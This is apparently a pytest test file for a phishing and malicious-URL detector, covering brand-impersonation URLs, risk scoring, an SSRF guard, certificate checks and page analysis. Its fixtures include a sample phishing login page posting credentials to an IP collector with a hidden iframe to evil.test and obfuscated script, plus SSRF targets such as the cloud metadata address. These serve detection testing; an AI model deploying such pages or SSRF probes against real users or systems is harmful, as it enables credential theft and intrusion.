"""URL structure analysis, live inspection (with SSRF guard), certificates and pages."""
import asyncio
import datetime
import http.server
import os
import sys
import threading
from pathlib import Path

import pytest

os.environ.setdefault("POSTGRES_URL", "sqlite://")
sys.path.insert(0, str(Path(__file__).parent.parent))

from app.services import url_fetch
from app.services.url_analysis import score_url_detailed, typosquat_check
from app.services.url_deep import analyze_structure
from app.services.url_features import extract_url_features


def ids(url):
    return {s["id"] for s in analyze_structure(url)["signals"]}


def full_score(url, **kw):
    return score_url_detailed(
        url=url, safe_browsing=kw.pop("sb", {}), typosquat=typosquat_check(url.split("//")[-1].split("/")[0]),
        domain_age_days=kw.pop("age", None), lexical_analysis=extract_url_features(url),
        structure=analyze_structure(url), **kw,
    )


# ── Brand impersonation ───────────────────────────────────────────────────────

@pytest.mark.parametrize("url,expected", [
    ("http://paypal-login.xyz/verify", "brand_in_url"),              # exact brand + extra words
    ("http://paypal.com.evil-site.top/login", "brand_in_url"),       # brand as a subdomain of another site
    ("http://secure.microsoft.com.account-check.ru/", "brand_in_url"),
    ("https://paypa1.com/login", "digit_swap_brand"),
    ("https://g00gle-support.xyz", "digit_swap_brand"),
    ("https://xn--pypal-4ve.com/", "homoglyph_brand"),               # Cyrillic 'a'
])
def test_brand_impersonation_detected(url, expected):
    assert expected in ids(url)


@pytest.mark.parametrize("url", [
    "https://www.google.com/search?q=hi", "https://mail.google.com", "https://login.microsoftonline.com/common",
    "https://github.com/opencode-ai/opencode", "https://docs.python.org/3/", "https://www.wikipedia.org",
    "https://www.paypal.com/signin", "https://appleid.apple.com", "https://sbs.com.au", "https://www.amazon.in/",
])
def test_legitimate_sites_get_no_brand_or_structure_flags(url):
    result = analyze_structure(url)
    assert not result["signals"], result["signals"]
    assert result["trusted_apex"] or "sbs" in url


def test_userinfo_decoy_and_obfuscated_ip():
    assert "userinfo" in ids("http://paypal.com@203.0.113.9/login")
    assert "obf_ip" in ids("http://3232235777/a")
    assert "obf_ip" in ids("http://0xC0A80001/")


def test_shortener_hosting_dyndns_and_download():
    assert "shortener" in ids("https://bit.ly/3abc")
    assert "abused_host" in ids("https://myapp.vercel.app/login")
    assert "dyndns" in ids("http://update.duckdns.org/")
    assert "exec_download" in ids("http://files.example.test/setup.exe")
    assert "open_redirect" in ids("http://x.test/go?url=http://other.example/")


def test_dangerous_schemes():
    assert "danger_scheme" in ids("javascript:alert(1)")


def test_trusted_site_is_not_flagged_by_generic_signals():
    r = full_score("https://github.com/opencode-ai/opencode", ml={"available": True, "malicious_probability": 0.8} if False else None) \
        if False else full_score("https://github.com/opencode-ai/opencode")
    assert r["level"] == "low"


def test_local_blocklist_forces_critical():
    r = full_score("http://sentinel-blocklist-demo.test/login")
    assert r["score"] == 100.0 and r["level"] == "critical"


def test_safe_browsing_listing_sets_a_high_floor():
    r = full_score("https://totally-normal-name.org/", sb={"available": True, "flagged": True})
    assert r["score"] >= 70 and r["level"] in ("high", "critical")


def test_confident_ml_alone_reaches_moderate_but_not_high():
    r = full_score("https://random-new-site.org/", ml_analysis={"available": True, "malicious_probability": 0.98})
    assert r["level"] == "moderate"


def test_impersonation_plus_ml_is_high():
    r = full_score("http://paypal-login.xyz/verify", ml_analysis={"available": True, "malicious_probability": 0.99})
    assert r["level"] in ("high", "critical")


# ── SSRF guard ────────────────────────────────────────────────────────────────

@pytest.mark.parametrize("ip,public", [
    ("8.8.8.8", True), ("1.1.1.1", True), ("93.184.216.34", True),
    ("127.0.0.1", False), ("10.0.0.5", False), ("172.16.9.9", False), ("192.168.1.1", False),
    ("169.254.169.254", False),          # cloud metadata
    ("100.64.0.1", False), ("0.0.0.0", False), ("224.0.0.1", False),
    ("::1", False), ("fe80::1", False), ("fc00::1", False), ("::ffff:127.0.0.1", False),
    ("203.0.113.9", False),              # documentation range
    ("not-an-ip", False),
])
def test_is_public_address(ip, public):
    assert url_fetch.is_public_address(ip) is public


@pytest.mark.parametrize("target", [
    "http://127.0.0.1/", "http://169.254.169.254/latest/meta-data/", "http://[::1]/", "http://10.1.2.3:8080/admin",
    "http://localhost/",
])
def test_live_inspection_refuses_internal_targets(target):
    info = asyncio.run(url_fetch.inspect_live(target, timeout=5))
    assert info["available"] is False
    assert info.get("blocked") or info.get("reason"), info
    assert not info.get("page")


def test_live_inspection_refuses_unusual_ports():
    info = asyncio.run(url_fetch.inspect_live("http://8.8.8.8:6379/", timeout=5))
    assert info["available"] is False and "port" in (info.get("reason") or "")


def test_resolve_public_rejects_loopback_names():
    addrs, problem = asyncio.run(url_fetch.resolve_public("localhost", 80))
    assert problem is not None


# ── Certificates ──────────────────────────────────────────────────────────────

def make_cert(common_name, issuer_name=None, days_old=3, valid_days=90, sans=None):
    from cryptography import x509
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import ec
    from cryptography.x509.oid import NameOID

    key = ec.generate_private_key(ec.SECP256R1())
    subject = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, common_name)])
    issuer = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, issuer_name or common_name)])
    now = datetime.datetime.now(datetime.timezone.utc)
    builder = (x509.CertificateBuilder().subject_name(subject).issuer_name(issuer).public_key(key.public_key())
               .serial_number(x509.random_serial_number())
               .not_valid_before(now - datetime.timedelta(days=days_old))
               .not_valid_after(now - datetime.timedelta(days=days_old) + datetime.timedelta(days=valid_days)))
    if sans:
        builder = builder.add_extension(x509.SubjectAlternativeName([x509.DNSName(s) for s in sans]), critical=False)
    cert = builder.sign(key, hashes.SHA256())
    return cert.public_bytes(serialization.Encoding.DER)


def test_certificate_self_signed_new_and_mismatch():
    der = make_cert("other-site.com", days_old=2, sans=["other-site.com"])
    info = url_fetch.analyze_certificate(der, "paypal-login.xyz")
    assert info["self_signed"] and info["age_days"] == 2 and not info["hostname_match"]
    signals = {s["id"] for s in url_fetch.live_signals(
        {"tls": {**info, "trusted": False, "untrusted_reason": "self signed"}, "chain": [], "final_url": "https://paypal-login.xyz/"},
        "https://paypal-login.xyz/")}
    assert {"tls_self_signed", "tls_mismatch", "tls_new"} <= signals


def test_certificate_wildcard_and_expiry():
    der = make_cert("*.example.com", issuer_name="Some CA", days_old=400, valid_days=90, sans=["*.example.com"])
    info = url_fetch.analyze_certificate(der, "www.example.com")
    assert info["hostname_match"] and info["expired"] and not info["self_signed"] and info["wildcard"]
    assert not url_fetch.analyze_certificate(der, "a.b.example.com")["hostname_match"]   # wildcard = one label


# ── Page analysis ─────────────────────────────────────────────────────────────

PHISH_PAGE = """<html><head><title>PayPal - Log in to your account</title></head><body>
<h1>Log in</h1>
<form action="http://203.0.113.50/collect.php" method="post">
  <input type="email" name="u"><input type="password" name="p">
</form>
<iframe src="http://evil.test/x" width="0" height="0"></iframe>
<script>eval(unescape('%61%6c%65%72%74')); document.write(unescape('%3Cb%3E'));</script>
<img src="https://www.paypalobjects.com/logo.png">
<p>Please confirm your card number and CVV</p>
</body></html>"""


def test_phishing_page_is_recognised():
    page = url_fetch.analyze_page(PHISH_PAGE, "https://paypal-secure-login.xyz/signin")
    assert page["password_inputs"] == 1
    assert page["brand_in_title"] == "paypal"
    assert page["cross_domain_forms"] and page["ip_forms"]
    assert page["hidden_iframes"] == 1 and page["obfuscated_js"]
    assert page["hotlinked_brand_assets"] == "paypal"
    assert page["asks_sensitive"]
    signals = {s["id"] for s in url_fetch.live_signals(
        {"page": page, "chain": [], "final_url": "https://paypal-secure-login.xyz/signin"}, "https://paypal-secure-login.xyz/signin")}
    assert {"page_brand_login", "form_cross_pw", "hidden_iframe", "js_obfuscated"} <= signals


def test_real_brand_site_page_is_not_brand_impersonation():
    page = url_fetch.analyze_page(PHISH_PAGE.replace("203.0.113.50/collect.php", "www.paypal.com/auth"),
                                  "https://www.paypal.com/signin")
    assert page["brand_in_title"] is None and not page["cross_domain_forms"]


def test_tech_support_and_wallet_drainer_wording():
    page = url_fetch.analyze_page(
        "<html><body>Your computer is infected! Call Microsoft now. Connect wallet to claim airdrop. Seed phrase required.</body></html>",
        "https://prize-claim.example/")
    assert page["support_scam"] and page["wallet_drainer"]


# ── End-to-end fetch against a local server (guard relaxed for the test only) ─

class _Handler(http.server.BaseHTTPRequestHandler):
    def log_message(self, *args):
        pass

    def do_GET(self):
        if self.path == "/start":
            self.send_response(302); self.send_header("Location", "/login"); self.end_headers()
        elif self.path == "/login":
            body = PHISH_PAGE.encode()
            self.send_response(200); self.send_header("Content-Type", "text/html"); self.end_headers(); self.wfile.write(body)
        elif self.path == "/file":
            self.send_response(200); self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Disposition", "attachment; filename=a.exe"); self.end_headers(); self.wfile.write(b"MZ")
        elif self.path == "/loop":
            self.send_response(302); self.send_header("Location", "/loop"); self.end_headers()
        else:
            self.send_response(404); self.end_headers()


@pytest.fixture(scope="module")
def local_server():
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    yield f"http://127.0.0.1:{srv.server_address[1]}"
    srv.shutdown()


def test_follows_redirect_and_analyses_page(local_server):
    info = asyncio.run(url_fetch.inspect_live(local_server + "/start", timeout=8, allow_private=True))
    assert info["available"] and info["redirect_count"] == 1
    assert info["final_url"].endswith("/login")
    assert info["page"]["password_inputs"] == 1 and info["page"]["hidden_iframes"] == 1


def test_detects_forced_download(local_server):
    info = asyncio.run(url_fetch.inspect_live(local_server + "/file", timeout=8, allow_private=True))
    assert info["download"] is True
    assert "auto_download" in {s["id"] for s in url_fetch.live_signals(info, local_server + "/file")}


def test_redirect_loop_is_cut_off(local_server):
    info = asyncio.run(url_fetch.inspect_live(local_server + "/loop", timeout=8, allow_private=True))
    assert info["reason"] == "too many redirects"
